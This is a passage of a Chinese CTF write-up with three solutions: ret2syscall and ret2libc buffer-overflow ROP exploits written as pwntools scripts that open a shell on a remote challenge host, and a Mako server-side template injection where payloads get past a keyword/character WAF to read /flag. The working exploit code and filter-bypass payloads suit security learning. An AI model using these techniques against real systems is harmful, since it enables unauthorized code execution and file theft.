4080491b0 gadget_pop_ecx_ebx:   pop %ecx; pop %ebx; ret
5080491b6 gadget_pop_edx:       pop %edx; ret
6080491c1 gadget_int_0x80:      int $0x80
7
8$ readelf -s ret2syscall32 | grep data_buf
90804b3a0 data_buf
10
11$ objdump -d ret2syscall32 | grep -A3 '8049249:'
12 8049249:   8d 45 b8      lea -0x48(%ebp),%eax   ; buf at ebp-0x48
```

偏移 = 0x48 + 4 = 76 字节。

思路：先用 `read@plt` 把 `"/bin/sh\0"` 读进 `data_buf`，再布置寄存器通过 `int 0x80` 调 `execve`。但 `read@plt` 走 cdecl 调用约定，返回后栈上残留三个参数（fd、buf、count）。直接用 gadget 挨个弹掉太啰嗦，ROPgadget 搜到一条清理 gadget：

bash

```bash
1$ ROPgadget --binary ret2syscall32 | grep 'add esp, 8'
20x0804901f : add esp, 8 ; pop ebx ; ret
```

一次清掉 12 字节（3 个参数），干净利落。

exp 如下：

python

```python
1from pwn import *
2
3context.arch = 'i386'
4
5pop_eax     = 0x080491a6
6pop_ecx_ebx = 0x080491b0
7pop_edx     = 0x080491b6
8int_0x80    = 0x080491c1
9read_plt    = 0x08049050
10data_buf    = 0x0804b3a0
11cleanup     = 0x0804901f  # add esp, 8; pop ebx; ret
12offset      = 0x48 + 4
13
14r = remote('challenge.cyclens.tech', 30528)
15r.recvuntil(b'Input: ')
16
17payload = flat([
18    b'A' * offset,
19    # Part 1: read(0, data_buf, 8)
20    p32(read_plt),
21    p32(cleanup),         # read 返回到这里，清掉三个参数
22    p32(0),               # fd
23    p32(data_buf),        # buf
24    p32(8),               # count
25    # Part 2: execve(data_buf, 0, 0)
26    p32(pop_eax), p32(11),            # eax = 11 (execve)
27    p32(pop_edx), p32(0),             # edx = 0
28    p32(pop_ecx_ebx), p32(0), p32(data_buf),  # ecx = 0, ebx = data_buf
29    p32(int_0x80),                    # 触发 syscall
30])
31
32r.send(payload)
33r.send(b'/bin/sh\x00')
34r.sendline(b'cat flag*')
35r.interactive()
```

### FLAG

flag

```
🚩flag{sdhfeplm-01vn-4ab-8idn-rnuluryqiwn07}
```

## lit_ret2libc

### Challenge

> 这个程序里没有后门，但它调用了一些标准库函数。
> 当你无法直接找到 system() 或 /bin/sh 时，libc 就是你最好的朋友。
> 你能从程序的”记忆”中读取 libc 的秘密，并借用它的力量打开 shell 吗？

### Solution

源码提供了 `pop rdi; ret` 和 `xor rax, rax; ret` 两个 gadget。没有后门，没有 system，没有 /bin/sh。典型的 ret2libc：先泄露 GOT 中 puts 的地址算出 libc 基址，第二轮再调 `system("/bin/sh")`。

找齐地址和偏移：

bash

```bash
1$ objdump -d ret2libc | grep -E '<gadget_|<vuln>|<puts@plt'
2  401030 puts@plt
3  4011b7 gadget_pop_rdi:   pop rdi; ret
4  4011f0 vuln
5
6$ objdump -d ret2libc | grep -A5 'read@plt'
7  40121b:   lea -0x40(%rbp),%rax   ; buf at rbp-0x40
```

偏移 = 0x40 + 8 = 72。puts@got = 0x4033d8。

第一轮：用 `pop rdi; ret` 传 puts@got 给 puts@plt 打印 libc 地址，然后返回到 vuln 再打第二轮。但 64 位下通过 `ret` 跳转（而非 `call`）会让栈对齐差 8 字节，vuln 内部调用 printf 时崩溃。在返回到 vuln 前多垫一个 `ret` gadget 修复对齐。

bash

```bash
1$ objdump -d ret2libc | grep -E 'c3\s+ret'
2  40101a: c3   ret
```

第一轮 payload：

text

```
1[72 bytes padding]
2[pop_rdi] [puts_got] [ret] [puts_plt] [ret] [vuln]
```

拿到 puts 地址后查 libc 版本。泄露两个符号（puts + read）更精确：

bash

```bash
1$ curl -s 'https://libc.rip/api/find' \
2  -d '{"symbols":{"puts":"80e50","read":"114850"}}'
3libc6_2.35-0ubuntu3.13_amd64
4  puts:   0x80e50
5  system: 0x50d70
6  str_bin_sh: 0x1d8678
```

算出 `libc_base = leaked_puts - 0x80e50`，得到 `system` 和 `/bin/sh` 地址，第二轮直接 `system("/bin/sh")`。

python

```python
1from pwn import *
2
3context.arch = 'amd64'
4
5pop_rdi  = 0x4011b7
6puts_plt = 0x401030
7puts_got = 0x4033d8
8ret      = 0x40101a
9vuln     = 0x4011f0
10
11off_puts   = 0x80e50
12off_system = 0x50d70
13off_binsh  = 0x1d8678
14offset     = 0x40 + 8
15
16r = remote('challenge.cyclens.tech', 30399)
17r.recvuntil(b'Tell me your name: ')
18
19# Stage 1: leak puts, return to vuln
20payload1 = flat([
21    b'A' * offset,
22    p64(pop_rdi), p64(puts_got),
23    p64(ret),
24    p64(puts_plt),
25    p64(ret),
26    p64(vuln),
27])
28r.send(payload1)
29
30leak_puts = u64(r.recvline().strip().ljust(8, b'\x00'))
31libc_base = leak_puts - off_puts
32
33# Stage 2: system("/bin/sh")
34r.recvuntil(b'Tell me your name: ')
35payload2 = flat([
36    b'A' * offset,
37    p64(ret),
38    p64(pop_rdi), p64(libc_base + off_binsh),
39    p64(libc_base + off_system),
40])
41r.send(payload2)
42r.sendline(b'cat flag*')
43r.interactive()
```

### FLAG

flag

```
🚩flag{qoqqil9i-6f3g-4pq-8pyc-igiqocqicr973}
```

# Web

## lit_ezssti

### Challenge

> 缺什么补什么（x

### Solution

先打开首页看了一眼，页面很干净，只有一个 `tpl` 输入框，表单直接 `POST /`，下面有一个 `回显` 区域。这个布局基本已经把方向写明了，就是要往模板里塞东西看服务端怎么渲染。

第一步先做模板指纹识别，直接扔几组最常见的语法进去：

text

```
1{{7*7}}
2${7*7}
3<%= 7*7 %>
4[[7*7]]
```

回显很有意思：

- `{{7*7}}` 原样输出，没有执行。
- `${7*7}` 直接返回 `WAF`。
- `<%= 7*7 %>` 返回 `WAF`。
- `[[7*7]]` 也返回 `WAF`。

这一步至少说明两件事：

- 不是上来就能打的 Jinja2。
- 服务端前面挂了一个比较粗暴的关键字/字符过滤。

然后继续看响应头，能看到 `Server: gunicorn`，这至少说明后端大概率是 Python 栈。基于这一点，我继续试探更像 Python 模板引擎的语法。

直接单独提交一个 `%`，结果回显：

text

```
1[渲染异常] SyntaxException: Invalid control line: '' at line: 1 char: 1
```

这个报错一下子就很像 **Mako** 了，因为 Mako 的控制行本来就是 `% if ...`、`% for ...` 这种形式。为了确认，直接上一个最简单的循环：

text

```
1% for i in range(3):
2hi
3% endfor
```

页面输出了三行 `hi`，说明判断没错，就是 **Mako SSTI**，而且 `% ...` 控制行是能正常执行的。

接着要做的就是摸 WAF 规则。这里不用一下子想 payload，先看哪些字符本身就会触发拦截。测下来最关键的几个点是：

- `${...}` 会被拦。
- `[` 和 `]` 会被拦。
- `.` 会被拦。
- 字面量 `flag` 也会被拦。

这几个限制加起来，其实就是不想让人舒服地写对象访问和读文件。比如正常情况下很自然会写：

python

```python
1${open('/flag').read()}
```

但这里这条路完全走不通，因为：

- `${...}` 先死。
- `.read()` 里的点也会死。
- `/flag` 里的 `flag` 还是会死。

既然表达式输出通道 `${...}` 被封了，就换一个思路，直接用代码块写回响应。Mako 的 `<% ... %>` 代码块还能执行，测试 payload 如下：

text

```
1<% getattr(context,'write')('OK') %>
```

回显成功变成了：

text

```
1OK
```

这一步很关键，后面其实就已经不是“能不能 RCE”了，而是“怎么在黑名单下把想看的内容拼出来并写回页面”。

这里用 `getattr(context,'write')` 也是为了顺手绕过点号过滤。本来会写成 `context.write('OK')`，但 `.` 被拦，所以直接换成 `getattr`。

确认有输出通道之后，先看文件系统里有什么，payload 写成：

text

```
1<%! import os %><% getattr(context,'write')(str(getattr(os,'listdir')('/'))) %>
```

回显里能看到这些关键路径：

text

```
1['root', 'proc', 'boot', 'mnt', 'opt', 'etc', 'media', 'home', 'sys', 'usr', 'lib', 'lib64', 'bin', 'dev', 'sbin', 'srv', 'run', 'tmp', 'var', 'app', 'flag', 'docker-entrypoint.sh']
```

这里直接就看见了 `/flag`，基本不用再绕远路了。

最后就是把读文件这一步写成不会触发 WAF 的形式。思路分三层：

1. 不用 `${...}`，改用 `<% ... %>`。
2. 不用 `.read()`，改成 `getattr(...,'read')()`。
3. 不直接写 `/flag`，改成 `'/f'+'lag'`。

最终 payload：

text

```
1<% getattr(context,'write')(str(getattr(open('/f'+'lag'),'read')())) %>
```

提交后页面直接回显了 flag。

回头看这题，核心其实就两步：

- 先从 `%` 报错和控制行执行把模板引擎锁到 Mako。
- 再用 `getattr(context,'write')` 拿到不依赖 `${...}` 和点号的输出能力。

剩下的就是黑名单绕过，题目本身没有再藏别的东西。

### FLAG

flag

```
🚩flag{stpas4m0-dqtq-4pz-81le-lukkhdsp8entf}
```
